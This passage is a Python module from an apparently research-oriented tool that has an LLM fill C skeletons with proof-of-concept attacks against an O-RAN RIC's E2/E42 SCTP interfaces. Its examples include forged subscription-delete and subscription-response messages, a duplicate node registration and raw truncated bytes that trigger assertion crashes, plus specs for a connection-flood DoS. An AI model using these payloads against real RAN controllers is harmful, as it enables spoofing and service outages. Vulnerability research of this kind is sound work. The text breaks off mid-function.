"""Reusable C skeleton fragments for LLM-based PoC generation.

Each skeleton provides the protocol boilerplate (SCTP, ASN.1, handshake)
and leaves clearly marked placeholders for the LLM-generated attack code.
This matches iFinder's design: the LLM focuses on the attack vector,
not the protocol machinery.
"""

from __future__ import annotations

# ---------------------------------------------------------------------------
# E42 path skeleton (port 36422): xApp registration via E42 Setup
# ---------------------------------------------------------------------------

E42_SKELETON = r"""/* PoC: {description}
 * Target: {target_path}
 * Auto-generated skeleton; attack function filled by LLM.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"
#include "E42setupResponse.h"
#include "XAPP-ID.h"
{extra_includes}

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18

static int sctp_fd = -1;

/* --- Reusable helpers (skeleton) --- */

static int sctp_connect_e42(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    return ret;
}

static int recv_response(uint8_t *buf, size_t bufsz)
{
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int ret = sctp_recvmsg(sctp_fd, buf, bufsz, NULL, NULL, &sinfo, &flags);
    return ret;
}

static int send_e42_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14; /* E42setup */
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10;
    ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;

    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

static long parse_e42_setup_response(const uint8_t *buf, int len)
{
    E2AP_PDU_t *pdu = NULL;
    asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&pdu, buf, len);
    if (rv.code != RC_OK || pdu == NULL) return -1;
    if (pdu->present != E2AP_PDU_PR_successfulOutcome) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    if (so->procedureCode != 14) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    E42setupResponse_t *resp = &so->value.choice.E42setupResponse;
    long xapp_id = -1;
    for (int i = 0; i < resp->protocolIEs.list.count; i++) {
        E42setupResponseIEs_t *ie = (E42setupResponseIEs_t *)resp->protocolIEs.list.array[i];
        if (ie->id == 62) { xapp_id = ie->value.choice.XAPP_ID; break; }
    }
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return xapp_id;
}

/* --- LLM-generated attack function --- */

{attack_function}

/* --- Main --- */

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] {description}\n");

    if (sctp_connect_e42() < 0) return 1;
    printf("[poc] Connected to iApp on port %d.\n", TARGET_PORT);

    printf("[poc] Sending E42 Setup Request...\n");
    if (send_e42_setup() < 0) { close(sctp_fd); return 1; }

    usleep(2000000);
    uint8_t rbuf[8192];
    int rlen = recv_response(rbuf, sizeof(rbuf));
    if (rlen <= 0) {
        printf("[poc] No E42 Setup Response.\n");
        close(sctp_fd);
        return 1;
    }
    printf("[poc] E42 Setup Response: %d bytes\n", rlen);

    long my_xapp_id = parse_e42_setup_response(rbuf, rlen);
    printf("[poc] Assigned xapp_id = %ld\n", my_xapp_id);

    /* Execute the attack */
    {attack_call}

    close(sctp_fd);
    printf("[poc] Done.\n");
    return 0;
}
"""


# ---------------------------------------------------------------------------
# E2 path skeleton (port 36421): E2 node registration with CCA IE
# ---------------------------------------------------------------------------

E2_SKELETON = r"""/* PoC: {description}
 * Target: {target_path}
 * Auto-generated skeleton; attack function filled by LLM.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"
#include "E2nodeComponentConfigAddition-Item.h"
#include "E2nodeComponentConfigAddition-List.h"
#include "E2nodeComponentInterfaceNG.h"
#include "E2nodeComponentID.h"
#include "E2nodeComponentConfiguration.h"
{extra_includes}

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36421
#define E2AP_PPID   18

static int sctp_fd = -1;

/* --- Reusable helpers (skeleton) --- */

static int sctp_connect_e2(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    return ret;
}

static int recv_pdu(void)
{
    uint8_t buf[8192];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int ret = sctp_recvmsg(sctp_fd, buf, sizeof(buf), NULL, NULL, &sinfo, &flags);
    return ret;
}

static int send_e2_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1; /* E2setup */
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    /* IE 1: TransactionID */
    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49;
    ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 7;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    /* IE 2: GlobalE2node-ID: gNB ID=77 (different from emu_agent ID=1) */
    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 3;
    ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie2->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x04;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0xD0;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    /* IE 3: RANfunctions-List (one KPM entry) */
    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10;
    ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;
    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    /* IE 4: E2nodeComponentConfigAddition (id=50) — REQUIRED for CCA assertion */
    E2setupRequestIEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 50;
    ie4->criticality = 0;
    ie4->value.present = E2setupRequestIEs__value_PR_E2nodeComponentConfigAddition_List;

    E2nodeComponentConfigAddition_ItemIEs_t *cca_ie = calloc(1, sizeof(*cca_ie));
    cca_ie->id = 51;
    cca_ie->criticality = 0;
    cca_ie->value.present =
        E2nodeComponentConfigAddition_ItemIEs__value_PR_E2nodeComponentConfigAddition_Item;
    E2nodeComponentConfigAddition_Item_t *cca =
        &cca_ie->value.choice.E2nodeComponentConfigAddition_Item;

    cca->e2nodeComponentInterfaceType = E2nodeComponentInterfaceType_ng;
    cca->e2nodeComponentID.present = E2nodeComponentID_PR_e2nodeComponentInterfaceTypeNG;
    E2nodeComponentInterfaceNG_t *ng = calloc(1, sizeof(*ng));
    const char *amf = "amf-poc";
    ng->amf_name.buf = (uint8_t *)strdup(amf);
    ng->amf_name.size = strlen(amf);
    cca->e2nodeComponentID.choice.e2nodeComponentInterfaceTypeNG = ng;

    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.size = 1;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.size = 1;

    ASN_SEQUENCE_ADD(&ie4->value.choice.E2nodeComponentConfigAddition_List.list, cca_ie);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie4);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

/* --- LLM-generated attack function --- */

{attack_function}

/* --- Main --- */

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] {description}\n");

    if (sctp_connect_e2() < 0) return 1;
    printf("[poc] Connected to RIC on port %d.\n", TARGET_PORT);

    printf("[poc] Sending E2 Setup Request (with CCA)...\n");
    if (send_e2_setup() < 0) { close(sctp_fd); return 1; }

    usleep(1000000);
    int ret = recv_pdu();
    printf("[poc] E2 Setup Response: %d bytes\n", ret);
    if (ret <= 0) {
        printf("[poc] No E2 Setup Response.\n");
        close(sctp_fd);
        return 1;
    }

    /* Execute the attack */
    {attack_call}

    close(sctp_fd);
    printf("[poc] Done.\n");
    return 0;
}
"""


# ---------------------------------------------------------------------------
# Attack code examples per pattern (shown to the LLM as reference)
# ---------------------------------------------------------------------------

CODEC_EXAMPLES: dict[str, str] = {
    "missing_identity_validation": r"""
/* Example: send E42 RIC Subscription Delete with forged xapp_id */
#include "E42RICsubscriptionDeleteRequest.h"

static int send_forged_e42_sub_delete(long forged_xapp_id)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 16; /* E42RICsubscriptionDelete */
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42RICsubscriptionDeleteRequest;

    E42RICsubscriptionDeleteRequest_t *out =
        &im->value.choice.E42RICsubscriptionDeleteRequest;

    /* IE: XAPP_ID (forged value) */
    E42RICsubscriptionDeleteRequest_IEs_t *ie_xapp = calloc(1, sizeof(*ie_xapp));
    ie_xapp->id = 62;
    ie_xapp->criticality = 0;
    ie_xapp->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_XAPP_ID;
    ie_xapp->value.choice.XAPP_ID = forged_xapp_id;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_xapp);

    /* IE: RICrequestID (fabricated) */
    E42RICsubscriptionDeleteRequest_IEs_t *ie_ric = calloc(1, sizeof(*ie_ric));
    ie_ric->id = 29;
    ie_ric->criticality = 0;
    ie_ric->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_RICrequestID;
    ie_ric->value.choice.RICrequestID.ricRequestorID = 9999;
    ie_ric->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ric);

    /* IE: RANfunctionID */
    E42RICsubscriptionDeleteRequest_IEs_t *ie_ran = calloc(1, sizeof(*ie_ran));
    ie_ran->id = 5;
    ie_ran->criticality = 0;
    ie_ran->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_RANfunctionID;
    ie_ran->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ran);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}
""",

    "missing_ownership_check": r"""
/* Example: send E42 RIC Subscription Delete with another xApp's ID */
/* Same structure as missing_identity_validation but uses a different
   xapp_id that belongs to another registered xApp. */
#include "E42RICsubscriptionDeleteRequest.h"

/* Use send_forged_e42_sub_delete() from the missing_identity_validation
   example, but pass another xApp's assigned xapp_id instead of 9999. */
""",

    "unchecked_reference": r"""
/* Example: send a forged RIC Subscription Response on E2 path */
#include "RICaction-Admitted-Item.h"

static int send_forged_sub_response(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_successfulOutcome;
    pdu.choice.successfulOutcome = calloc(1, sizeof(SuccessfulOutcome_t));
    SuccessfulOutcome_t *so = pdu.choice.successfulOutcome;
    so->procedureCode = 8; /* RICsubscription */
    so->criticality = 0;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;
    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    /* IE: RICrequestID (non-existent ID) */
    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29;
    ie1->criticality = 0;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 9999;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie1);

    /* IE: RANfunctionID */
    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5;
    ie2->criticality = 0;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie2);

    /* IE: RICaction-Admitted-List */
    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 17;
    ie3->criticality = 0;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;
    RICaction_Admitted_ItemIEs_t *ai = calloc(1, sizeof(*ai));
    ai->id = 14;
    ai->criticality = 0;
    ai->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    ai->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, ai);
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie3);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}
""",

    "duplicate_e2_node": r"""
/* Example: send E2 Setup Request with same global_e2_node_id as emu_agent.
   The emu_agent already registered with PLMN=50501, ngran_gNB, NB_ID=1.
   Sending a second E2 Setup from a new SCTP connection with the same
   identity triggers assert in add_map_e2_node_sad (duplicate node). */
#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"

static int send_duplicate_e2_setup(int fd)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1;  /* E2setup */
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    /* IE: TransactionID */
    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49;
    ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 42;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    /* IE: GlobalE2node-ID — MUST match emu_agent's identity exactly */
    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 20;
    ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    ie2->value.choice.GlobalE2node_ID.present = GlobalE2node_ID_PR_gNB;
    GlobalE2node_gNB_ID_t *gnb = calloc(1, sizeof(*gnb));
    /* PLMN = 505-01 → 05 f5 01 */
    gnb->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gnb->global_gNB_ID.plmn_id.size = 3;
    gnb->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gnb->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gnb->global_gNB_ID.plmn_id.buf[2] = 0x01;
    /* NB_ID = 1 (28 bits) */
    gnb->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gnb->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gnb->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gnb->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    gnb->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x10; /* 1 << 4 */
    ie2->value.choice.GlobalE2node_ID.choice.gNB = gnb;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    /* IE: RANfunctions-List (one dummy entry with ranFunctionID) */
    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10;
    ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;
    RANfunction_ItemIEs_t *ri = calloc(1, sizeof(*ri));
    ri->id = 8;
    ri->criticality = 0;
    ri->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    ri->value.choice.RANfunction_Item.ranFunctionID = 148;  /* KPM */
    ri->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, ri);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}
""",

    "absent_field": r"""
/* Example: send truncated RICsubscriptionRequest after valid E2 Setup */
/* Raw ASN.1 APER bytes: 1 IE instead of required 3.
   Decoder indexes past protocolIEs.list.array → assert. */
static const unsigned char truncated_sub_request[] = {
    0x00, 0x08, 0x00,
    0x0e,
    0x00, 0x00, 0x01,
    0x00, 0x1d, 0x00, 0x05,
    0x00, 0x00, 0x01, 0x00, 0x00
};

static int send_truncated_message(void)
{
    int ret = sctp_sendmsg(sctp_fd, truncated_sub_request,
                           sizeof(truncated_sub_request),
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    return ret;
}
""",

    "unbounded_allocation": r"""
/* Example: open multiple SCTP connections, each doing E42 Setup.
   The main() loop opens NUM_CONNECTIONS, sends E42 Setup on each,
   and prints @@DOS_REQUESTED@@ / @@DOS_CONNECTED@@ markers. */
/* NOTE: For unbounded_allocation the LLM should replace the entire
   main() function, not just the attack function, because the DoS
   pattern requires a connection loop, not a single post-handshake attack. */
""",

    "residual_state": r"""
/* Example: connect, register, abrupt disconnect, reconnect.
   The main() uses two sessions:
   1. Connect + E42 Setup → get xapp_id_1 → abrupt close (SO_LINGER RST)
   2. Reconnect + E42 Setup → get xapp_id_2 → compare
   Print @@XAPP_ID_1@@ and @@XAPP_ID_2@@ markers for MeasurementOracle. */
/* NOTE: For residual_state the LLM should replace the entire main(),
   as the pattern requires reconnection logic. */
""",
}


# ---------------------------------------------------------------------------
# Attack spec per pattern: tells the LLM what to generate
# ---------------------------------------------------------------------------

ATTACK_SPECS: dict[str, str] = {
    "missing_identity_validation": (
        "After E42 Setup, send an E42_RIC_SUBSCRIPTION_DELETE_REQUEST with a "
        "forged xapp_id (e.g. 9999, different from the assigned one) and a "
        "fabricated ric_req_id (ricRequestorID=9999). This exercises "
        "find_ric_req_map_ric_id() in map_ric_id.c which asserts when the "
        "mapping is not found."
    ),
    "missing_ownership_check": (
        "After E42 Setup, send an E42_RIC_SUBSCRIPTION_DELETE_REQUEST with "
        "the ASSIGNED xapp_id but a fabricated ric_req_id that belongs to "
        "no active subscription. This exercises the ownership check path "
        "where the RIC looks up a subscription by ric_req_id."
    ),
    "duplicate_e2_node": (
        "Open a NEW SCTP connection to port 36421 and send an E2 Setup Request "
        "with the SAME GlobalE2node-ID as the emu_agent (PLMN=50501, ngran_gNB, "
        "NB_ID=1). The emu_agent must already be connected. The RIC's Debug-build "
        "assertion in add_map_e2_node_sad fires when it finds a duplicate node "
        "identity in the E2 node table. Key: the GlobalE2node-ID fields (PLMN, "
        "gNB type, NB_ID) must be byte-identical to the emu_agent's registration. "
        "To hit a DIFFERENT crash site, vary the RANfunctions-List content or "
        "the TransactionID while keeping the GlobalE2node-ID the same."
    ),
    "unchecked_reference": (
        "After E2 Setup, send a RIC_SUBSCRIPTION_RESPONSE (SuccessfulOutcome, "
        "procedureCode=8) with a RICrequestID that was never registered "
        "(ricRequestorID=9999). This exercises stop_pending_event which "
        "calls bi_map_extract_right and asserts on lookup failure."
    ),
    "absent_field": (
        "After E2 Setup with CCA, send a truncated RICsubscriptionRequest "
        "that has only 1 IE instead of the required 3. Use raw bytes, not "
        "ASN.1 encoding, since a well-formed encoder cannot produce a "
        "truncated message. The decoder indexes past the end of "
        "protocolIEs.list.array."
    ),
    "unbounded_allocation": (
        "Open NUM_CONNECTIONS (10) separate SCTP connections to port 36422, "
        "send E42 Setup Request on each. Count how many succeed. Print "
        "@@DOS_REQUESTED=N@@ before and @@DOS_CONNECTED=N@@ after the "
        "loop for the MeasurementOracle."
    ),
    "residual_state": (
        "Session 1: connect to port 36422, send E42 Setup, receive response, "
        "extract xapp_id_1, then abruptly close (SO_LINGER with timeout=0 "
        "to send RST). Wait 1s. Session 2: reconnect, send E42 Setup, "
        "extract xapp_id_2. Print @@XAPP_ID_1=N@@ and @@XAPP_ID_2=N@@ "
        "markers for the MeasurementOracle. If xapp_id_2 > xapp_id_1, "
        "the old entry was not cleaned up."
    ),
}


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def get_skeleton(pattern_id: str) -> str:
    """Return the appropriate skeleton template for the given pattern."""
    from .poc_builder import engine_key
    pattern_id = engine_key(pattern_id)
    e42_patterns = {
        "missing_identity_validation",
        "missing_ownership_check",
        "unbounded_allocation",
        "residual_state",
    }
    if pattern_id in e42_patterns:
        return E42_SKELETON
    return E2_SKELETON


def get_codec_example(pattern_id: str) -> str:
    """Return an ASN.1 construction example for the given pattern."""
    return CODEC_EXAMPLES.get(pattern_id, "")


def get_attack_spec(pattern_id: str) -> str:
    """Return the attack specification for the given pattern."""
    return ATTACK_SPECS.get(pattern_id, "")


def get_protocol_path(pattern_id: str) -> str:
    """Return 'E42' or 'E2' depending on the pattern's protocol path."""
    from .poc_builder import engine_key
    pattern_id = engine_key(pattern_id)
    e42_patterns = {
        "missing_identity_validation",
        "missing_ownership_check",
        "unbounded_allocation",
        "residual_state",
    }
    return "E42" if pattern_id in e42_patterns else "E2"


def infer_poc_metadata(pattern_id: str) -> tuple[bool, bool]:
    """Return (needs_agent, needs_asn) for a given pattern."""
    from .poc_builder import engine_key
    pattern_id = engine_key(pattern_id)
    e42_patterns = {
        "missing_identity_validation",
        "missing_ownership_check",
        "unbounded_allocation",
        "residual_state",
    }
    # duplicate_e2_node is E2-path but needs emu_agent for the existing node
    agent_needed_e2 = {"duplicate_e2_node"}
    if pattern_id in e42_patterns or pattern_id in agent_needed_e2:
        return True, True  # needs emu_agent running, uses ASN.1
    return False, True  # E2 path: no agent needed, uses ASN.1


def extract_includes_from_example(pattern_id: str) -> str:
    """Extract #include lines from the codec example for a pattern."""
    example = CODEC_EXAMPLES.get(pattern_id, "")
    includes = []
    for line in example.splitlines():
        stripped = line.strip()
        if stripped.startswith("#include"):
            includes.append(stripped)
    return "\n".join(includes)


def fill_skeleton(
    pattern_id: str,
    attack_function: str,
    attack_call: str,
    extra_includes: str = "",
    description: str = "",
    target_path: str = "",
) -> str:
    """Substitute attack code into the skeleton template.

    This keeps the skeleton boilerplate intact (SCTP, handshake, codec)
    and only injects the LLM-generated attack function.
    """
    skeleton = get_skeleton(pattern_id)
    example_includes = extract_includes_from_example(pattern_id)
    all_includes = "\n".join(
        filter(None, [example_includes, extra_includes])
    )
    return (
        skeleton
        .replace("{description}", description[:200])
        .replace("{target_path}", target_path)
        .replace("{extra_includes}", all_includes)
        .replace("{attack_function}", attack_function)
